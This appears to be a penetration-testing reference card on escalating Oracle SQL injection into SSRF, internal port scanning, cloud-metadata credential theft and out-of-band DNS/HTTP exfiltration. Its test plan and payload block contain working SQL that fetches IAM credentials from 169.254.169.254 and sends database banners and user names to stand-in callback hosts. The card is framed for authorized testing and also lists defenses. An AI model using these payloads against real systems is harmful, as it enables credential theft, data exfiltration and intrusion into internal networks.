# Oracle SQL Injection to SSRF/XSPA and OOB Exfiltration

`pentesting-web/sql-injection/oracle-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/oracle-injection.md)

> Oracle PL/SQL network packages (UTL_HTTP, UTL_TCP, UTL_SMTP, DBMS_LDAP, UTL_INADDR, DBMS_CLOUD) let a SQL-injection point make outbound HTTP/TCP/DNS requests for SSRF, port scanning, cloud-metadata theft and blind data exfiltration.

## Fire when you see (fingerprints)
- Oracle DB backend (ORA-##### error codes in responses, e.g. ORA-31203, ORA-29276, ORA-29263, ORA-24247, ORA-29257)
- SQL injection sink against an Oracle data source
- v$version / v$instance / dual references work; PL/SQL error text


## Test Plan
> Senior-tester execution order for Oracle SQLi → SSRF/XSPA/OOB exfiltration. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm (a) a working SQLi sink that lands an Oracle subquery/expression, and (b) the backend is Oracle — `ORA-#####` codes, `v$version`/`v$instance`/`dual` resolve (Fire-when-you-see) · *expect:* both true · *→* pass: P1 · fail: not an Oracle injection point, stop (this card is the OOB escalation of an existing Oracle SQLi, not the SQLi discovery).
- [P0.2] proxy on; stand up an OAST/Collaborator host you control for the OOB channel; keep a known-open and a known-closed control host for calibration; baseline a benign `SELECT ... FROM dual`.

**P1 · Surface mapping**
- [P1.1] enumerate reachable network packages for the effective principal — `SELECT host,lower_port,upper_port,privilege,status FROM user_host_aces` — and note which of UTL_HTTP / HTTPURITYPE / DBMS_LDAP / UTL_TCP / UTL_SMTP / UTL_INADDR / DBMS_CLOUD have both EXECUTE and ACL reach (also inspect app-owned PL/SQL wrappers that may expose calls when direct EXECUTE is revoked).

**P2 · Detection probes**
- [P2.1] *do:* OOB canary — `DBMS_LDAP.INIT('<uniq>.oob.example',80)` or `UTL_INADDR.GET_HOST_ADDRESS('<uniq>.oob.example')` (Payloads) · *expect:* DNS hit at your OAST host = outbound egress exists (ORA-31203/29257 still prove the lookup fired) · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* HTTP egress — `UTL_HTTP.request('http://<oob-host>/ping')` from dual · *expect:* HTTP hit at your host, or an ORA that localizes the failure (24247 ACL-denied / 29273 generic) · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* enable `UTL_HTTP.SET_DETAILED_EXCP_SUPPORT(TRUE)`, then classify the error per Detection — 24247=ACL denied · 29257=DNS unresolved · 29024=TLS/cert · 29263=HTTP-proto (non-HTTP service answered) · 29276=timeout · *expect:* a consistent, repeatable error class per host:port · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* calibrate the oracle — fire the same primitive at the known-open vs known-closed control host, repeated for timing stability · *expect:* a stable, reproducible delta (DNS/HTTP hit or distinct ORA) that is not a one-off · *→* pass: P4. *floor:* never label a port open/closed from a single Oracle error — compare against controls.

**P4 · Exploitation ladder** (stop at one-record proof)
- [P4.1] *do:* SSRF to internal — `UTL_HTTP.request(...)` / `HTTPURITYPE(...).getclob()` against an internal host, add headers via `BEGIN_REQUEST`+`SET_HEADER` where needed (Payloads) · *expect:* internal response body returned/observable · *→* pass: P4.2.
- [P4.2] *do:* cloud metadata — `UTL_HTTP.BEGIN_REQUEST('http://169.254.169.254/...')` (+`Metadata-Flavor: Google` for GCP) (Payloads) · *expect:* metadata document returned · *→* pass: P4.3. *floor:* fetch the metadata path that proves reach; pull ONE IAM credential, redact it, stop — do not use the credential.
- [P4.3] *do:* blind exfil — DNS-safe hex label `LOWER(RAWTOHEX(UTL_RAW.CAST_TO_RAW(SUBSTR(<val>,1,20))))||'.oob.example'` (Payloads) · *expect:* a decodable value arrives at your OAST host · *→* pass: P5. *floor:* exfil your own non-PII marker (e.g. the `v$version` banner), not third-party data.

**P5 · Escalation & chaining**
- [P5.1] *do:* metadata → `.../iam/security-credentials/<role>` → read the temporary creds (Escalation) · *expect:* one STS credential set returned · *→* ceiling: cloud credential theft; hand to cloud-IAM. *floor:* capture ONE redacted cred as proof, then stop — no API calls with it.
- [P5.2] *do:* internal port scan via `UTL_TCP.open_connection` / `UTL_SMTP.OPEN_CONNECTION` across a SMALL, named set of ports · *expect:* per-port reachability from ORA deltas (29276 timeout vs 29278 peer-answered) · *→* map one or two live internal services. *floor:* low volume, a handful of ports, stop at the trend — never sweep full ranges (noise/availability).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture the injected SQL, the OOB hit (OAST log / response body), the calibration pair (open-vs-closed control), the decoded exfil sample, and one redacted metadata cred — raw req/resp + OAST screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (OOB confirmed → SSRF → metadata/cred theft), not imagined; a lone ORA is not a port state (Notes).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (ACL restricted to exact host:port, EXECUTE revoked, egress to link-local blocked) with evidence ref to this card's results and engagement memory — refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback (DNS or HTTP) arrives at the operator's OAST from the DB server's egress when the injected Oracle network-package expression fires — blind is still confirmed — calibrated against a known-open AND a known-closed control host (a lone `ORA-#####` is never a port state).
- **Success shapes:** DNS callback via `DBMS_LDAP.INIT` / `UTL_INADDR.GET_HOST_ADDRESS` (unique label; fires even when the SQL ultimately errors — `ORA-31203`/`29257`); HTTP callback via `UTL_HTTP.request` / `HTTPURITYPE().getclob()` / stateful `BEGIN_REQUEST`+`SET_HEADER` / `DBMS_CLOUD.SEND_REQUEST`; TCP reachability via `UTL_TCP.open_connection` / `UTL_SMTP.OPEN_CONNECTION` (`ORA-29276` timeout vs `ORA-29278`+SMTP `421` peer-answered); internal reach = a metadata/body response returned (169.254.169.254) or a stable ORA delta vs control. The per-error map (24247 ACL-denied / 29257 DNS / 29024 TLS-cert / 29263 HTTP-proto / 29273 generic) is calibration, not a standalone signal.
- **Benign proof (floor):** unique-token OOB first (side-effect-free) for reachability; calibrate open-vs-closed control before labeling a port; for metadata, fetch the path that proves reach, capture ONE IAM credential redacted and DO NOT use it; exfil only your own non-PII marker (the `v$version` banner); a small named port set, no full sweeps; no persistence.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — cloud metadata / internal-admin reached and a privileged/credential response returned; internal service reached with a meaningful response = High; outbound-only DNS/HTTP callback = Medium.
- **Fallback:** clean deterministic oracle (unique-token OOB callback + open/closed control calibration).

**Dedup:** per-input · key = the SQLi sink (host + route-template + injected param) reaching an Oracle network package — each injection point its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm Oracle via error strings and dual/v$ queries
- Enumerate effective network ACL surface the account can reach: SELECT host,lower_port,upper_port,privilege,status FROM user_host_aces
- Reproduce host-precedence with DBMS_NETWORK_ACL_UTILITY.CONTAINS_HOST(target, host)
- Calibrate OOB/port-state against known-open and known-closed controls; enable UTL_HTTP.SET_DETAILED_EXCP_SUPPORT(TRUE) before treating an error as a port state
- Distinguish failure signals: ORA-24247 = ACL denied, ORA-29257 = DNS name not resolved, ORA-29024 = TCP/TLS reached but cert validation failed, ORA-29273 = generic UTL_HTTP failure, ORA-29263 = HTTP protocol error (connection reached non-HTTP/HTTP service)


## Exploitation
- UTL_HTTP.request('http://169.254.169.254/latest/meta-data/...') - most common OOB/SSRF primitive, also rudimentary port scan via http://host:port
- HTTPURITYPE('http://...').getclob() - alternate HTTP GET fetch
- DBMS_LDAP.INIT(host,port) - DNS exfil + port scanner (returns session value on connect, ORA-31203 on failure)
- UTL_SMTP.OPEN_CONNECTION(host,port,timeout) - TCP reachability (ORA-29276 timeout, ORA-29278 with SMTP 421 = peer answered)
- UTL_TCP.open_connection + write_line/get_line - raw TCP, craft arbitrary method+headers to query cloud metadata of any provider
- UTL_INADDR.GET_HOST_ADDRESS(label) - forces DNS resolution for blind exfil (NOT an ACL bypass on supported releases)
- Stateful UTL_HTTP BEGIN_REQUEST + SET_HEADER - reach authenticated internal APIs/metadata needing custom headers (e.g. Metadata-Flavor: Google)
- DBMS_CLOUD.SEND_REQUEST (Autonomous DB / cloud-enabled) - GET/PUT/POST/HEAD/DELETE with JSON headers+body, credential_name=>NULL for anonymous endpoints


## Escalation
- SSRF -> cloud instance metadata service (169.254.169.254) -> IAM/security-credentials theft
- Blind SQLi -> OOB DNS/HTTP channel for data exfiltration (hex-encode + chunk + index for reordering)
- Outbound TCP control -> internal port scanning / service interaction from DB server
- UTL_HTTP wallet_path => 'system:' may enable HTTPS callouts without a hand-built wallet on newer releases


## Bypasses
- Encode exfil value as DNS-safe hex label: LOWER(RAWTOHEX(UTL_RAW.CAST_TO_RAW(SUBSTR(...,1,20)))) || '.01.oob.example'
- Callback can still be observed even when the SQL expression ultimately raises an error
- Application-owned PL/SQL wrappers may expose network calls when direct package EXECUTE is revoked (inspect grants, validation, effective principal, call path)


## Payloads
```
select UTL_HTTP.request('http://169.254.169.254/latest/meta-data/iam/security-credentials/adminrole') from dual
SELECT HTTPURITYPE('http://169.254.169.254/latest/meta-data/instance-id').getclob() FROM dual
SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.<uniq>.burpcollaborator.net',80) FROM dual
UTL_HTTP.BEGIN_REQUEST('http://169.254.169.254/computeMetadata/v1/instance/id','GET'); UTL_HTTP.SET_HEADER(req,'Metadata-Flavor','Google')
SELECT UTL_HTTP.REQUEST('https://oob.example/ping', wallet_path => 'system:') FROM dual
DBMS_CLOUD.SEND_REQUEST(credential_name=>NULL, uri=>'https://oob.example/db', method=>DBMS_CLOUD.METHOD_GET, headers=>JSON_OBJECT(...))
SELECT UTL_INADDR.GET_HOST_ADDRESS(LOWER(RAWTOHEX(UTL_RAW.CAST_TO_RAW(SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),1,20))))||'.01.oob.example') FROM dual
```


## Tools
- ODAT (quentinhardy/odat) - utlhttp, httpuritype, utltcp modules; test-module and --scan-ports (requires Oracle creds, no dbms_cloud module)
- docker-oracle-12c (MaksymBilenko) for lab setup
- Burp Collaborator / OAST


## Notes
- Since Oracle 11g fine-grained network ACLs cover UTL_TCP/SMTP/MAIL/HTTP/INADDR, DBMS_LDAP, HttpUriType; EXECUTE grant and reach permission are separate conditions
- Never label a port open/closed from one Oracle error; compare repeatable timing + detailed exceptions against controls
- DBMS_CLOUD timeout arg controls async work-request polling, not synchronous TCP connect/read timeout
- ODAT does not auto-convert a web SQLi point into an OOB payload
- Defenses: bind variables, revoke EXECUTE on network packages, restrict ACLs to exact host/port, block DB egress to link-local metadata


## Related
- SQL injection to SSRF/XSPA (ibreak.software)
- mssql-injection.md
